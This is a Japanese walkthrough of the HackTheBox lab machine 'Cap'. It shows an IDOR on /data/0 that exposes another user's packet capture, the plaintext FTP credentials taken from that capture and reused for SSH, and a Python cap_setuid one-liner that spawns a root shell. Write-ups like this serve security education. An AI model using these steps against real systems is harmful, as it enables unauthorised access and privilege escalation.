# Cap

| | |
|---|---|
| OS | Linux (Ubuntu 20.04) |
| Difficulty | Easy |
| 攻略日 | 2022-01-13 |
| 主要テクニック | IDOR によるpcap取得 / 認証情報の平文漏洩 / `cap_setuid` capability による権限昇格 |

## Summary

Webダッシュボードのパケットキャプチャ機能に IDOR があり、他ユーザーのキャプチャ結果（`/data/0`）をダウンロードできる。そのpcapにFTPの平文認証情報が含まれており、同じ認証情報でSSHログインが可能。`python3.8` に `cap_setuid` capability が付与されているため、これを悪用してroot権限を取得する。

## Recon

### nmap

```
$ sudo nmap -sS 10.10.10.245
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

FTP(21)、SSH(22)、HTTP(80) が開いている。

![](../img/Cap_01.png)

### Web (port 80)

`http://10.10.10.245/` は Security Dashboard。サイドバーに「Security Snapshot (5 Second PCAP + Analysis)」があり、短時間のパケットキャプチャを取得・ダウンロードできる。

![](../img/Cap_02.png)

## Foothold

### IDOR でpcapを取得

Security Snapshot のURLが `http://10.10.10.245/data/<id>` という連番になっている。自分のキャプチャは `/data/0` 以外の番号だが、`/data/0` にアクセスすると別ユーザー（おそらく管理者）のキャプチャを取得できる。

> 補足: これは IDOR (Insecure Direct Object Reference) の典型例。オブジェクトをURL中の連番IDだけで参照し、そのIDに対する所有者チェックをしていないため、IDを書き換えるだけで他人のリソースにアクセスできる。`/data/0` のように端の値・小さい値を試すのが定石。

![](../img/Cap_03.png)

Download ボタンでpcapを保存し、Wiresharkで開く。

![](../img/Cap_04.png)

### pcapから平文認証情報を抽出

FTPのパケットを絞り込み、TCPストリームをたどると、FTPの `USER` / `PASS` が平文で流れている。

```
USER nathan
PASS <REDACTED>
230 Login successful.
```

![](../img/Cap_06.png)
![](../img/Cap_07.png)

> 補足: FTP(21)は制御チャネルを暗号化しないため、認証情報・コマンド・ファイル名がすべて平文で流れる。キャプチャを取れる位置にいれば認証情報はそのまま読める。

### FTP / SSH ログイン

取得した認証情報でFTPにログインし、`user.txt` を確認。

```
$ ftp 10.10.10.245
Name: nathan
230 Login successful.
ftp> ls
... user.txt
```

![](../img/Cap_08.png)
![](../img/Cap_09.png)

同じ認証情報がSSHでも通る（パスワードの使い回し）。

```
$ ssh nathan@10.10.10.245
Welcome to Ubuntu 20.04.2 LTS
```

![](../img/Cap_12.png)

user flag: `<REDACTED>`

## Privilege Escalation

### sudo は不可

```
$ sudo -l
Sorry, user nathan may not run sudo on cap.
```

### capability の確認

`getcap` でファイルに付与された capability を列挙する。

```
$ getcap -r / 2>/dev/null
/usr/bin/python3.8 cap_setuid+ep
/usr/bin/ping     cap_net_raw+ep
...
```

`/usr/bin/python3.8` に `cap_setuid` が付いている。

![](../img/Cap_14.png)

> 補足: `cap_setuid` は、setuidビットなしでもプロセスが任意のUIDに切り替えられる権限。pythonにこれが付いていると、python内から `os.setuid(0)` でUID 0 (root) になり、そのままrootシェルを起動できる。SUIDバイナリ探索だけでなく capability の確認 (`getcap -r /`) も権限昇格の常套手段。

### root取得

```
$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# id
uid=0(root) ...
```

![](../img/Cap_15.png)

root flag: `<REDACTED>`

## Lessons Learned

- 連番で参照できるエンドポイントを見たら、まず端の値（`0` など）で他人のリソースにアクセスできないか試す。
- FTPなど平文プロトコルのキャプチャは、それ自体が認証情報の供給源になる。
- Linuxの権限昇格では SUID だけでなく file capability (`getcap -r /`) も必ず確認する。`cap_setuid` 付きのインタプリタは即rootに繋がる。
- パスワードの使い回し（FTPとSSHが同一）は横移動の定番ポイント。
